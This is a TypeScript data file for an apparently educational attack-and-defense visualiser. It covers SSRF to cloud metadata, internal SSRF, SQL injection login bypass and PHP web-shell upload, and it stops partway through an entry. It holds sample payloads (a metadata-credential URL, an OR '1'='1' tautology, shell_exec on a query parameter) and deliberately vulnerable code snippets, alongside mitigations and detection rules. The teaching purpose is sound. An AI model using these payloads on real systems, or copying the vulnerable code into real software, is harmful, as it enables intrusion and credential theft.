import type { FullEnTranslation } from "./types";

export const STANDALONE_WEB_EN: Record<string, FullEnTranslation> = {
  "ssrf-imds": {
    name: "SSRF → IMDS",
    subtitle: "Cloud metadata credential theft",
    overview: {
      fullName: "Server-Side Request Forgery to Cloud Instance Metadata",
      description:
        "When a web backend fetches a user-supplied URL without validating destination IP ranges, an attacker can abuse the server as a proxy to reach private or link-local endpoints—such as 169.254.169.254—to steal temporary IAM credentials.",
      facts: [
        { label: "Category", value: "Cloud / AppSec (OWASP A10)" },
        { label: "Weakness", value: "CWE-918 (SSRF)" },
        { label: "ATT&CK", value: "T1552.005 (Cloud Instance Metadata API)" },
        { label: "Target IP", value: "169.254.169.254 (Link-Local)" },
        { label: "Mitigation", value: "IMDSv2 + Egress IP Allowlist" },
      ],
    },
    mitigation: {
      title: "Enforce URL allowlist + block private CIDRs + require IMDSv2",
      vulnerableSnippet: `// Vulnerable: directly fetches any URL provided by the client
export async function fetchPreview(url: string) {
  const res = await fetch(url);
  return await res.text();
}`,
      secureSnippet: `// Secure: resolve DNS, reject RFC1918/link-local CIDRs, disable redirects
export async function fetchPreview(rawUrl: string) {
  const url = new URL(rawUrl);
  if (url.protocol !== "https:") throw new Error("HTTPS required");
  await assertPublicHostNotLinkLocal(url.hostname); // block 169.254.0.0/16, 10.0.0.0/8, 127.0.0.0/8
  const res = await fetch(url, { redirect: "error" });
  return await res.text();
}`,
      explanation:
        "Validating the protocol and resolved DNS IP address immediately before opening the connection prevents DNS rebinding, while requiring AWS IMDSv2 session tokens (PUT /latest/api/token) protects the infrastructure layer.",
    },
    branches: {
      attack: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          internet: { name: "Internet", address: "Public Path" },
          "web-server": { name: "Web App", address: "203.0.113.10" },
          "cloud-imds": { name: "Cloud IMDSv1", address: "169.254.169.254" },
        },
        steps: [
          {
            title: "Probe URL Preview Endpoint",
            summary: "Attacker discovers server-side URL fetch feature",
            detail:
              "The attacker discovers the /api/fetch-preview endpoint, which accepts a JSON url field and returns the server-fetched page contents to the user.",
            nodeStates: {
              attacker: "RECON",
            },
            facts: [
              { label: "Endpoint", value: "POST /api/fetch-preview" },
              { label: "Input", value: "JSON { url }" },
              { label: "Next", value: "Test link-local address" },
            ],
          },
          {
            title: "Inject Link-Local Metadata URL",
            summary: "Payload targets 169.254.169.254",
            detail:
              "Instead of an external site, the attacker supplies the link-local cloud metadata address 169.254.169.254 in the request body.",
            nodeStates: {
              attacker: "EXPLOIT",
              "web-server": "PROCESSING",
            },
            facts: [
              { label: "Payload", value: "169.254.169.254" },
              { label: "Trust Boundary", value: "Crosses into internal VPC network" },
            ],
          },
          {
            title: "Server Pivots to IMDSv1",
            summary: "Web App fetches metadata on the attacker's behalf",
            detail:
              "Because IMDSv1 only requires a plain HTTP GET from inside the instance and the application does not check CIDR ranges, the server retrieves IAM role credentials.",
            nodeStates: {
              "web-server": "PIVOT",
              "cloud-imds": "EXPOSED",
            },
            facts: [
              { label: "Authentication", value: "None (IMDSv1)" },
              { label: "Leaked Data", value: "AccessKeyId + Secret + Token" },
            ],
          },
          {
            title: "IAM Credential Exfiltration",
            summary: "Temporary role keys leak in the HTTP response",
            detail:
              "The vulnerable preview endpoint reflects the raw IMDS JSON back to the attacker, handing over temporary cloud credentials for lateral movement.",
            nodeStates: {
              attacker: "KEYS STOLEN",
              "web-server": "LEAKED",
            },
            facts: [
              { label: "Impact", value: "IAM Role Compromise" },
              { label: "Blast Radius", value: "S3 / Secrets / Internal APIs" },
            ],
          },
        ],
        events: {
          "ssrf-atk-1": {
            packetLabel: "POST /api/fetch-preview (probe)",
            info: 'POST /api/fetch-preview {"url":"https://example.com"}',
          },
          "ssrf-atk-2": {
            packetLabel: "SSRF Payload → 169.254.169.254",
            info: 'POST /api/fetch-preview {"url":"http://169.254.169.254/..."}',
            inspector: {
              seenOn: "Public Edge → Web App",
              highlights: [
                {
                  label: "Link-Local SSRF Target",
                  explanation:
                    "169.254.169.254 is unreachable from the internet, but directly accessible from inside cloud compute instances.",
                },
              ],
              decodedSections: [
                {
                  title: "URL Parser Breakdown",
                  entries: [
                    {
                      key: "Scheme",
                      value: "http:",
                      note: "Plaintext protocol allowed without restriction.",
                    },
                    {
                      key: "Host",
                      value: "169.254.169.254",
                      note: "Link-local IPv4 metadata address (RFC 3927).",
                    },
                    { key: "Path", value: "/latest/meta-data/iam/" },
                  ],
                },
              ],
            },
          },
          "ssrf-atk-3": {
            packetLabel: "GET /latest/meta-data/iam/security-credentials/",
            info: "GET /latest/meta-data/iam/security-credentials/prod-role",
          },
          "ssrf-atk-4": {
            packetLabel: "200 OK (AccessKeyId + Token)",
            info: "200 OK { AccessKeyId, SecretAccessKey, Token }",
          },
          "ssrf-atk-5": {
            packetLabel: "200 OK (IAM Credentials Leaked)",
            info: "200 OK preview body contains temporary IAM credentials",
            inspector: {
              seenOn: "Web App → Attacker",
              decodedSections: [
                {
                  title: "Compromised Asset Summary",
                  entries: [
                    { key: "Credential Type", value: "Temporary STS Session" },
                    {
                      key: "Impact",
                      value: "Attacker can assume the EC2 IAM Role externally",
                    },
                  ],
                },
              ],
            },
          },
        },
        outro: {
          title: "IAM Credentials Successfully Stolen",
          subtitle: "Unvalidated server fetch exposed VPC metadata",
          summary:
            "Because the application trusted the client URL and the host accepted IMDSv1 GET requests without a session token, external requests reached internal metadata directly. Switch to DEFEND mode above to see how IMDSv2 + CIDR filtering prevent this.",
          facts: [
            { label: "Root Cause", value: "No CIDR validation + IMDSv1" },
            { label: "Remediation Layers", value: "App Allowlist + Host IMDSv2" },
          ],
        },
      },
      defend: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          waf: { name: "Egress Guard", address: "203.0.113.5" },
          "web-server": { name: "Web App", address: "203.0.113.10" },
          "cloud-imds": { name: "Cloud IMDSv2", address: "169.254.169.254" },
          siem: { name: "SIEM / SOC", address: "10.0.99.50" },
        },
        steps: [
          {
            title: "Attacker Sends SSRF Payload",
            summary: "Same link-local URL is sent to the preview API",
            detail:
              "The attacker sends the identical 169.254.169.254 payload through the edge proxy toward the hardened Web App.",
            nodeStates: {
              attacker: "PAYLOAD",
              waf: "INSPECT",
            },
            facts: [
              { label: "Defense 1", value: "App-Level CIDR Block" },
              { label: "Defense 2", value: "IMDSv2 Token Required" },
            ],
          },
          {
            title: "App Blocks Link-Local CIDR",
            summary: "DNS/IP guard rejects 169.254.0.0/16 before fetching",
            detail:
              "Before opening an outbound socket, the backend inspects the DNS-resolved IP address, rejects RFC 3927 link-local, RFC 1918 private, and loopback ranges, and logs the event to SIEM.",
            nodeStates: {
              "web-server": "REJECTED",
              "cloud-imds": "IMDSv2 ONLY",
              siem: "ALERT",
            },
            facts: [
              { label: "HTTP Status", value: "403 Forbidden" },
              { label: "IMDSv2 Status", value: "401 without PUT token" },
            ],
          },
          {
            title: "Request Denied & SOC Alerted",
            summary: "Zero internal traffic reaches IMDS",
            detail:
              "The attacker receives a generic 403 response without leaking internal topology, while SIEM flags the SSRF attempt for SOC triage.",
            nodeStates: {
              attacker: "403 BLOCKED",
              "web-server": "SECURE",
            },
            facts: [
              { label: "Credential Leak", value: "None (0 bytes)" },
              { label: "Detection", value: "Real-time SIEM rule" },
            ],
          },
        ],
        events: {
          "ssrf-def-1": {
            packetLabel: "POST /api/fetch-preview (169.254.169.254)",
            info: 'POST /api/fetch-preview {"url":"http://169.254.169.254/..."}',
          },
          "ssrf-def-2": {
            packetLabel: "SIEM Alert: SSRF_LINK_LOCAL_BLOCKED",
            info: "BLOCKED SSRF target 169.254.169.254 (RFC3927)",
            inspector: {
              telemetry: {
                sensor: "App Egress Guard + IMDSv2",
                ruleName: "Block Non-Public & Link-Local Egress Targets",
                matchedInput: "http://169.254.169.254/latest/meta-data/iam/",
                explanation:
                  "The egress guard detected the 169.254.0.0/16 link-local range and aborted the outbound connection. Even if bypassed, IMDSv2 still rejects GET requests without an X-aws-ec2-metadata-token header.",
                mitigationHint: "Enable HttpTokens=required and HopLimit=1 on cloud instances.",
              },
            },
          },
          "ssrf-def-3": {
            packetLabel: "403 Forbidden (Target disallowed)",
            info: "HTTP/1.1 403 Forbidden (Target URL not permitted)",
          },
        },
        outro: {
          title: "SSRF Prevented in Depth",
          subtitle: "Defense-in-depth stops application pivot & metadata access",
          summary:
            "Combining outbound IP validation in application code with mandatory IMDSv2 tokens at the cloud layer prevents metadata theft even if one layer is misconfigured.",
          facts: [
            { label: "Layer 7 Fix", value: "CIDR & Scheme Allowlist" },
            { label: "Infra Fix", value: "IMDSv2 (HttpTokens=required)" },
          ],
        },
      },
    },
  },

  "ssrf-internal": {
    name: "Internal SSRF",
    subtitle: "Pivot to internal APIs & port scan via webhook",
    overview: {
      fullName: "Server-Side Request Forgery to Internal Services & Admin API",
      description:
        "Features like webhook testers, PDF converters, or link importers often fetch user-supplied URLs from the server. Without private IP blocking (RFC 1918/loopback) and service-to-service authentication, attackers can scan internal ports and reach private Admin APIs behind the firewall.",
      facts: [
        { label: "Category", value: "Web / AppSec (OWASP A10)" },
        { label: "Weakness", value: "CWE-918 (SSRF Internal Pivot)" },
        { label: "ATT&CK", value: "T1190 (Exploit Public-Facing App)" },
        { label: "Target", value: "RFC 1918 (10.0.0.0/8) & 127.0.0.1" },
        { label: "Mitigation", value: "Domain Allowlist + Private IP Block + mTLS" },
      ],
    },
    mitigation: {
      title: "Validate DNS + block RFC 1918/loopback CIDRs + enforce internal mTLS",
      vulnerableSnippet: `// Vulnerable: directly fetches webhook URL from user input
export async function testWebhook(webhookUrl: string) {
  const res = await fetch(webhookUrl, { method: "POST" });
  return await res.text();
}`,
      secureSnippet: `// Secure: resolve DNS, reject private/loopback IPs, and allow public HTTPS only
export async function testWebhook(rawUrl: string) {
  const url = new URL(rawUrl);
  if (url.protocol !== "https:") throw new Error("HTTPS required");
  const ips = await dns.lookup(url.hostname, { all: true });
  if (ips.some((entry) => isPrivateOrLoopbackIp(entry.address))) {
    throw new Error("Internal IP target forbidden");
  }
  return await fetch(url, { method: "POST", redirect: "error" });
}`,
      explanation:
        "Checking DNS resolution results right before connecting blocks access to 127.0.0.1, 10.0.0.0/8, 172.16.0.0/12, and 192.168.0.0/16 while defeating DNS rebinding; inside the internal network, admin APIs must also enforce mTLS or service tokens.",
    },
    branches: {
      attack: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          internet: { name: "Internet", address: "Public Path" },
          "web-server": { name: "Webhook API", address: "203.0.113.10" },
          "app-server": { name: "Internal Admin API", address: "10.0.10.20:8080" },
          database: { name: "Internal DB", address: "10.0.20.30" },
        },
        steps: [
          {
            title: "Send Internal URL to Webhook Endpoint",
            summary: "Attacker injects private VPC address 10.0.10.20:8080",
            detail:
              "Instead of an external webhook domain, the attacker points the webhookUrl field to internal private IP 10.0.10.20:8080/admin/export to probe services behind the firewall.",
            nodeStates: {
              attacker: "SSRF PROBE",
            },
            facts: [
              { label: "Endpoint", value: "POST /api/webhooks/test" },
              { label: "Internal Target", value: "http://10.0.10.20:8080/admin/export" },
            ],
          },
          {
            title: "Webhook API Pivots Internally",
            summary: "Server forwards the request across the VPC boundary",
            detail:
              "Because the Webhook API does not validate RFC 1918 IP ranges and shares the VPC subnet with the Admin API, the server opens a direct connection to internal port 8080.",
            nodeStates: {
              "web-server": "PIVOT",
              "app-server": "NO AUTH",
            },
            facts: [
              { label: "Trust Boundary", value: "Perimeter firewall bypassed" },
              { label: "Admin API Flaw", value: "Implicitly trusts internal subnet traffic" },
            ],
          },
          {
            title: "Admin API Queries Sensitive DB Data",
            summary: "Endpoint /admin/export extracts the user directory",
            detail:
              "Assuming the request came from a trusted service, the Internal Admin API immediately queries the internal database and returns account records.",
            nodeStates: {
              "app-server": "ACCESSED",
              database: "READ",
            },
            facts: [
              { label: "Query", value: "Export users & API keys" },
              { label: "Authentication", value: "None (implicit trust)" },
            ],
          },
          {
            title: "Internal Response Leaks to Attacker",
            summary: "Admin API output is reflected via webhook test response",
            detail:
              "The webhook test endpoint reflects the internal service response body back to the client, leaking user records and private network topology.",
            nodeStates: {
              attacker: "DATA LEAKED",
              "web-server": "LEAKED",
            },
            facts: [
              { label: "Impact", value: "Data breach + network mapping" },
              { label: "Follow-on Risk", value: "Exploit other internal services" },
            ],
          },
        ],
        events: {
          "ssrf-int-atk-1": {
            packetLabel: "POST /webhooks/test → 10.0.10.20:8080",
            info: 'POST /api/webhooks/test {"webhookUrl":"http://10.0.10.20:8080/admin/export"}',
            inspector: {
              seenOn: "Attacker → Webhook API",
              highlights: [
                {
                  label: "Private Subnet SSRF Target",
                  explanation:
                    "10.0.10.20:8080 is an RFC 1918 private address reachable only from inside the server's internal network.",
                },
              ],
              decodedSections: [
                {
                  title: "Target URL Analysis",
                  entries: [
                    { key: "Scheme", value: "http:" },
                    { key: "Private IP", value: "10.0.10.20 (RFC 1918)" },
                    { key: "Port", value: "8080 (Admin API)" },
                  ],
                },
              ],
            },
          },
          "ssrf-int-atk-2": {
            packetLabel: "POST /admin/export (VPC Pivot)",
            info: "POST http://10.0.10.20:8080/admin/export",
          },
          "ssrf-int-atk-3": {
            packetLabel: "SELECT id, email, api_token FROM users",
            info: "Query exporting admin accounts & API tokens",
          },
          "ssrf-int-atk-4": {
            packetLabel: "Rows: admin@corp + api_key_...",
            info: "250 rows of admin credentials returned",
          },
          "ssrf-int-atk-5": {
            packetLabel: "200 OK (Internal Admin Data Leaked)",
            info: "200 OK internal Admin API response preview sent to client",
            inspector: {
              seenOn: "Webhook API → Attacker",
              decodedSections: [
                {
                  title: "Internal Pivot Impact",
                  entries: [
                    { key: "Breached Service", value: "Admin API 10.0.10.20:8080" },
                    { key: "Leaked Data", value: "Superadmin roster & API keys" },
                  ],
                },
              ],
            },
          },
        },
        outro: {
          title: "Internal Network Pivoted via SSRF",
          subtitle: "Unrestricted URL input + internal implicit trust exposed the Admin API",
          summary:
            "The attacker used the public server as a proxy to reach a private Admin API intended to be isolated behind the firewall. Enable DEFEND mode to see layered mitigation.",
          facts: [
            { label: "Root Cause", value: "No CIDR filter + no internal mTLS" },
            { label: "Remediation Layers", value: "DNS Allowlist + Zero Trust mTLS" },
          ],
        },
      },
      defend: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          waf: { name: "WAF & Egress Guard", address: "203.0.113.5" },
          "web-server": { name: "Webhook API (Hardened)", address: "203.0.113.10" },
          "app-server": { name: "Admin API (mTLS)", address: "10.0.10.20:8080" },
          siem: { name: "SIEM / SOC", address: "10.0.99.50" },
        },
        steps: [
          {
            title: "Attacker Sends Private URL to Webhook",
            summary: "Payload 10.0.10.20:8080 passes the edge WAF",
            detail:
              "The attacker submits the same internal address to /api/webhooks/test, which is now protected by egress validation and CIDR filtering.",
            nodeStates: {
              attacker: "SSRF PROBE",
              waf: "INSPECT",
            },
            facts: [
              { label: "Defense 1", value: "Block RFC 1918 & Loopback" },
              { label: "Defense 2", value: "Admin API requires mTLS" },
            ],
          },
          {
            title: "Egress Guard Rejects RFC 1918 CIDR",
            summary: "Connection to 10.0.0.0/8 aborted & alert sent to SIEM",
            detail:
              "Before opening a socket, the URL parser & DNS guard detect that 10.0.10.20 falls inside RFC 1918 private space, abort the request, and log the incident to SIEM.",
            nodeStates: {
              "web-server": "CIDR BLOCKED",
              "app-server": "PROTECTED",
              siem: "ALERT",
            },
            facts: [
              { label: "HTTP Status", value: "403 Forbidden" },
              { label: "Zero Trust Policy", value: "Admin API rejects non-mTLS" },
            ],
          },
          {
            title: "Pivot Thwarted & SOC Alerted",
            summary: "Zero internal packets reach the Admin API",
            detail:
              "The attacker receives only a generic 403 response without probing open ports or internal services, while the SOC receives SSRF telemetry.",
            nodeStates: {
              attacker: "403 BLOCKED",
              "web-server": "SECURE",
            },
            facts: [
              { label: "Data Leaked", value: "0 bytes" },
              { label: "Service Status", value: "Admin API remains isolated" },
            ],
          },
        ],
        events: {
          "ssrf-int-def-1": {
            packetLabel: "POST /webhooks/test (10.0.10.20:8080)",
            info: 'POST /api/webhooks/test {"webhookUrl":"http://10.0.10.20:8080/..."}',
          },
          "ssrf-int-def-2": {
            packetLabel: "SIEM Alert: SSRF_RFC1918_BLOCKED",
            info: "BLOCKED private SSRF target 10.0.10.20:8080 (RFC1918)",
            inspector: {
              telemetry: {
                sensor: "Webhook Egress Guard + Zero Trust",
                ruleName: "Block RFC 1918, Loopback & Non-HTTPS Egress Targets",
                matchedInput: "http://10.0.10.20:8080/admin/export",
                explanation:
                  "The egress guard rejects 10.0.0.0/8 private addresses and plaintext HTTP before opening a socket, while the internal Admin API enforces mTLS client certificates.",
                mitigationHint:
                  "Route all outbound webhook traffic through a dedicated egress proxy (Smokescreen/Envoy).",
              },
            },
          },
          "ssrf-int-def-3": {
            packetLabel: "403 Forbidden (Internal URL rejected)",
            info: "HTTP/1.1 403 Forbidden (Private network targets forbidden)",
          },
        },
        outro: {
          title: "Internal SSRF Prevented",
          subtitle: "CIDR + DNS validation + Zero Trust mTLS stopped the VPC pivot",
          summary:
            "Combining egress scheme/CIDR restrictions with mTLS authentication on the Admin API ensures the public server cannot be abused to scan or breach private services.",
          facts: [
            { label: "Egress Filter", value: "HTTPS Allowlist + RFC 1918 Block" },
            { label: "Internal Network", value: "Zero Trust mTLS" },
          ],
        },
      },
    },
  },

  "sqli-auth-bypass": {
    name: "SQL Injection",
    subtitle: "Authentication bypass via string concatenation",
    overview: {
      fullName: "Authentication Bypass via SQL Injection",
      description:
        "When user input is concatenated directly into a SQL query string without bound parameters, quotes and logical operators alter the query syntax so the database approves login without checking the password.",
      facts: [
        { label: "Category", value: "Web / AppSec (OWASP A03)" },
        { label: "Weakness", value: "CWE-89 (SQL Injection)" },
        { label: "ATT&CK", value: "T1190 (Exploit Public-Facing Application)" },
        { label: "Target", value: "PostgreSQL / Auth Query" },
        { label: "Mitigation", value: "Parameterized Queries ($1, $2)" },
      ],
    },
    mitigation: {
      title: "Replace string interpolation with parameterized queries",
      vulnerableSnippet: `-- Vulnerable: input alters SQL syntax structure
const sql = "SELECT id, role FROM users WHERE username = '" + user + "' AND pass = '" + pass + "'";`,
      secureSnippet: `-- Secure: database compiles query before binding values
const res = await db.query(
  "SELECT id, role FROM users WHERE username = $1 AND pass_hash = $2",
  [user, hashedPass]
);`,
      explanation:
        "Parameterized queries send SQL structure and input values separately, so quotes in user input are treated strictly as literal data—never as SQL commands.",
    },
    branches: {
      attack: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          internet: { name: "Internet", address: "Public Path" },
          "web-server": { name: "Login API", address: "203.0.113.10" },
          database: { name: "Users DB", address: "10.0.20.30" },
        },
        steps: [
          {
            title: "Send Tautology Payload",
            summary: "Inject quote and OR '1'='1' into username",
            detail:
              "The attacker submits admin' OR '1'='1' -- in the login form to close the SQL string literal and comment out the rest of the password check.",
            nodeStates: {
              attacker: "SQLI",
            },
            facts: [
              { label: "Vector", value: "POST /login (username)" },
              { label: "Comment Token", value: "-- truncates password check" },
            ],
          },
          {
            title: "Concatenated Query Hits DB",
            summary: "Database evaluates WHERE ... OR TRUE",
            detail:
              "The Login API builds an unsafe query string and sends it to PostgreSQL. Because '1'='1' always evaluates to true, the WHERE clause returns the admin row without verifying the password.",
            nodeStates: {
              "web-server": "VULN SQL",
              database: "BREACHED",
            },
            facts: [
              { label: "Executed SQL", value: "WHERE username='admin' OR '1'='1' --" },
              { label: "Matched Row", value: "id=1, role=admin" },
            ],
          },
          {
            title: "Admin Session Cookie Issued",
            summary: "Attacker logs in without a valid password",
            detail:
              "The Login API treats the returned row as a valid authentication and issues a Set-Cookie header containing an administrator session token.",
            nodeStates: {
              attacker: "ADMIN SESSION",
            },
            facts: [
              { label: "Impact", value: "Full Authentication Bypass" },
              { label: "Privilege", value: "role=admin" },
            ],
          },
        ],
        events: {
          "sqli-atk-1": {
            packetLabel: "POST /login (admin' OR '1'='1' --)",
            info: "POST /login username=admin' OR '1'='1' --",
            inspector: {
              seenOn: "Public Edge → Login API",
              highlights: [
                {
                  label: "SQL Tautology Injection",
                  explanation:
                    "The quote closes the string literal; OR '1'='1' forces a true condition; '--' comments out the trailing AND password=... check.",
                },
              ],
              decodedSections: [
                {
                  title: "Query AST Mutation",
                  entries: [
                    { key: "Intended", value: "WHERE username = ? AND pass = ?" },
                    {
                      key: "Actual",
                      value: "WHERE username = 'admin' OR '1'='1' --' AND pass = 'anything'",
                    },
                  ],
                },
              ],
            },
          },
          "sqli-atk-2": {
            packetLabel: "SELECT ... WHERE username='admin' OR '1'='1'",
            info: "Query: SELECT id, role FROM users WHERE username='admin' OR '1'='1' --",
          },
          "sqli-atk-3": {
            packetLabel: "Row: { id: 1, role: 'admin' }",
            info: "DataRow: id=1, username=admin, role=admin",
          },
          "sqli-atk-4": {
            packetLabel: "302 Found + Set-Cookie: session=admin",
            info: "HTTP/1.1 302 Found (Authenticated as admin)",
          },
        },
        outro: {
          title: "Authentication Bypassed",
          subtitle: "Data and commands mixed inside a single SQL string",
          summary:
            "Because the SQL engine interpreted the attacker's quotes as command syntax, password verification was completely bypassed.",
          facts: [
            { label: "Root Cause", value: "String concatenation in SQL" },
            { label: "Primary Fix", value: "Prepared statements ($1, $2)" },
          ],
        },
      },
      defend: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          waf: { name: "WAF", address: "203.0.113.5" },
          "web-server": { name: "Login API", address: "203.0.113.10" },
          database: { name: "Users DB", address: "10.0.20.30" },
          siem: { name: "SIEM / SOC", address: "10.0.99.50" },
        },
        steps: [
          {
            title: "Parameterized Query Neutralizes Input",
            summary: "Input is sent to the API as bound parameter $1",
            detail:
              "Even if it bypasses edge filters, the Login API passes username as parameter $1. PostgreSQL literally searches for a user named \"admin' OR '1'='1' --\".",
            nodeStates: {
              "web-server": "BIND $1",
              database: "0 ROWS",
            },
            facts: [
              { label: "Protocol", value: "PGSQL Parse + Bind" },
              { label: "Matched Rows", value: "0" },
            ],
          },
          {
            title: "Login Rejected & Attempt Logged",
            summary: "401 response returned; alert sent to SIEM",
            detail:
              "Authentication fails cleanly with 401 Unauthorized while telemetry logs the suspicious SQL pattern.",
            nodeStates: {
              attacker: "401 REJECTED",
              siem: "LOGGED",
            },
            facts: [
              { label: "Response", value: "401 Unauthorized" },
              { label: "Bypassable?", value: "No" },
            ],
          },
        ],
        events: {
          "sqli-def-1": {
            packetLabel: "POST /login (admin' OR '1'='1' --)",
            info: "POST /login username=admin' OR '1'='1' --",
          },
          "sqli-def-2": {
            packetLabel: "Bind $1 = literal string",
            info: "Parse: SELECT ... WHERE username = $1 | Bind $1 = \"admin' OR '1'='1' --\"",
          },
          "sqli-def-3": {
            packetLabel: "SIEM Telemetry: SQLI_PATTERN_OBSERVED",
            info: "Login failed safely; SQL tautology signature logged",
            inspector: {
              telemetry: {
                sensor: "Prepared Statement + Auth Telemetry",
                ruleName: "Parameterized Query Prevents Syntax Injection",
                matchedInput: "admin' OR '1'='1' --",
                explanation:
                  "PostgreSQL's extended query protocol separates the Parse phase (SQL structure) from Bind (parameter values), making syntax manipulation impossible.",
              },
            },
          },
          "sqli-def-4": {
            packetLabel: "401 Unauthorized",
            info: "HTTP/1.1 401 Unauthorized (Invalid credentials)",
          },
        },
        outro: {
          title: "Injection Neutralized",
          subtitle: "Code and data remain strictly separated",
          summary:
            "Prepared statements make SQL injection structurally impossible even when input contains quotes or logical operators.",
          facts: [
            { label: "Mechanism", value: "Extended Query Parse + Bind" },
            { label: "Outcome", value: "0 rows matched, returned 401" },
          ],
        },
      },
    },
  },

  php2shell: {
    name: "PHP2Shell",
    subtitle: "Malicious PHP file upload leading to Web Shell",
    overview: {
      fullName: "Unrestricted File Upload to PHP Web Shell (PHP2Shell RCE)",
      description:
        "When a file upload feature only checks the client-supplied Content-Type header without validating extensions, magic bytes, or disabling script execution in /uploads/, an attacker can upload a .php file containing shell commands to achieve Remote Code Execution (RCE) on the server.",
      facts: [
        { label: "Category", value: "Web / AppSec (OWASP A04)" },
        { label: "Weakness", value: "CWE-434 (Unrestricted File Upload)" },
        { label: "ATT&CK", value: "T1505.003 (Web Shell)" },
        { label: "Risky Extensions", value: ".php, .phtml, .php5, .phar" },
        { label: "Mitigation", value: "MIME Allowlist + Non-Exec Storage" },
      ],
    },
    mitigation: {
      title: "Disable PHP execution in upload folders & store files outside webroot",
      vulnerableSnippet: `# Vulnerable: /uploads/ folder is also forwarded to PHP-FPM
location ~ \\.php$ {
  include fastcgi_params;
  fastcgi_pass unix:/run/php/php-fpm.sock;
}`,
      secureSnippet: `# Secure: completely block script execution in public upload directories
location ~* ^/uploads/.*\\.(php|phtml|phar|cgi|pl)$ {
  return 403;
}
# + Validate magic bytes (finfo), rename to UUID, & store in object storage`,
      explanation:
        "Disabling the PHP handler on /uploads/ prevents scripts from running even if a file lands there, while magic-byte inspection, an extension allowlist (.jpg/.png), and UUID renaming outside the webroot close upload RCE completely.",
    },
    branches: {
      attack: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          internet: { name: "Internet", address: "Public Path" },
          "web-server": { name: "PHP Upload Portal", address: "203.0.113.10" },
          "app-server": { name: "Server OS Shell", address: "10.0.10.20" },
        },
        steps: [
          {
            title: "Upload shell.php Payload (MIME Spoof)",
            summary: "Attacker disguises a PHP script as a JPEG image",
            detail:
              "The attacker sends a multipart request to /upload.php with the .php extension on shell.php while spoofing the Content-Type header to image/jpeg to bypass naive checks.",
            nodeStates: {
              attacker: "UPLOAD .PHP",
            },
            facts: [
              { label: "Endpoint", value: "POST /upload.php" },
              { label: "Bypass Trick", value: "Spoofed Content-Type: image/jpeg" },
            ],
          },
          {
            title: "Server Stores Script in Webroot",
            summary: "/uploads/shell.php location returned to client",
            detail:
              "The server fails to verify magic bytes or file extension, saves shell.php directly inside the public /uploads/ directory, and returns its access URL.",
            nodeStates: {
              "web-server": "INFILTRATED",
            },
            facts: [
              { label: "Web Path", value: "/uploads/shell.php" },
              { label: "Flaw", value: "PHP execution enabled in /uploads/" },
            ],
          },
          {
            title: "Trigger Web Shell & Execute OS Commands",
            summary: "GET /uploads/shell.php?cmd=id executes shell commands",
            detail:
              "The attacker requests the newly uploaded file URL with query parameter ?cmd=. PHP-FPM executes shell_exec() directly on the server's operating system.",
            nodeStates: {
              "web-server": "WEB SHELL",
              "app-server": "RCE ACTIVE",
            },
            facts: [
              { label: "RCE Vector", value: "shell_exec($_GET['cmd'])" },
              { label: "Privilege", value: "www-data (web user)" },
            ],
          },
          {
            title: "Shell Output Returned to Attacker",
            summary: "Attacker gains remote command execution control",
            detail:
              "OS command output (uid, kernel info, and config file access) is returned over the HTTP response, giving the attacker a full foothold for persistence.",
            nodeStates: {
              attacker: "RCE SHELL",
              "web-server": "COMPROMISED",
            },
            facts: [
              { label: "Impact", value: "Full Remote Code Execution" },
              { label: "Follow-on Risk", value: "Steal .env / Network Pivot" },
            ],
          },
        ],
        events: {
          "php2shell-atk-1": {
            packetLabel: "POST /upload.php (shell.php)",
            info: 'POST /upload.php multipart filename="shell.php" (image/jpeg)',
            inspector: {
              seenOn: "Attacker → PHP Upload Portal",
              highlights: [
                {
                  label: "PHP Script Extension",
                  explanation:
                    "Filename ends in .php even though Content-Type is spoofed as image/jpeg.",
                },
                {
                  label: "PHP Web Shell Payload",
                  explanation:
                    "shell_exec() executes the URL cmd parameter directly in the OS shell.",
                },
              ],
              decodedSections: [
                {
                  title: "Multipart Upload Analysis",
                  entries: [
                    { key: "Filename", value: "shell.php" },
                    {
                      key: "Client Content-Type",
                      value: "image/jpeg (Spoofed)",
                      note: "This header is fully client-controlled and must never be trusted.",
                    },
                  ],
                },
              ],
            },
          },
          "php2shell-atk-2": {
            packetLabel: "201 Created (/uploads/shell.php)",
            info: '201 Created {"url":"/uploads/shell.php"}',
          },
          "php2shell-atk-3": {
            packetLabel: "GET /uploads/shell.php?cmd=id",
            info: "GET /uploads/shell.php?cmd=id%20%26%26%20uname%20-a",
            inspector: {
              seenOn: "Attacker → PHP Upload Portal",
              highlights: [
                {
                  label: "Remote OS Command",
                  explanation:
                    "The cmd query parameter is passed by PHP to the system shell to run id && uname -a.",
                },
              ],
            },
          },
          "php2shell-atk-4": {
            packetLabel: "/bin/sh -c 'id && uname -a'",
            info: "php-fpm spawn /bin/sh -c 'id && uname -a'",
          },
          "php2shell-atk-5": {
            packetLabel: "200 OK (uid=33(www-data) Linux)",
            info: "200 OK uid=33(www-data) gid=33(www-data) Linux ...",
            inspector: {
              seenOn: "PHP Upload Portal → Attacker",
              decodedSections: [
                {
                  title: "RCE Compromise Evidence",
                  entries: [
                    { key: "OS User", value: "www-data (uid=33)" },
                    {
                      key: "Impact",
                      value: "Arbitrary command execution via PHP Web Shell",
                    },
                  ],
                },
              ],
            },
          },
        },
        outro: {
          title: "Server Compromised via PHP Web Shell",
          subtitle: "Unvalidated upload + executable PHP directory caused RCE",
          summary:
            "The attacker bypassed the Content-Type filter by uploading shell.php and immediately executed OS commands from a browser. Enable DEFEND mode above to see how to close this gap.",
          facts: [
            { label: "Root Cause", value: "Trusted Content-Type + Webroot Exec" },
            { label: "Key Fix", value: "Magic Bytes + Non-Exec /uploads/" },
          ],
        },
      },
      defend: {
        nodeLabels: {
          attacker: { name: "Attacker", address: "198.51.100.44" },
          waf: { name: "WAF & Upload Guard", address: "203.0.113.5" },
          "web-server": { name: "Upload Portal (Hardened)", address: "203.0.113.10" },
          siem: { name: "SIEM / SOC", address: "10.0.99.50" },
        },
        steps: [
          {
            title: "Attacker Submits shell.php Upload",
            summary: "Same web shell payload is sent to WAF & Upload Guard",
            detail:
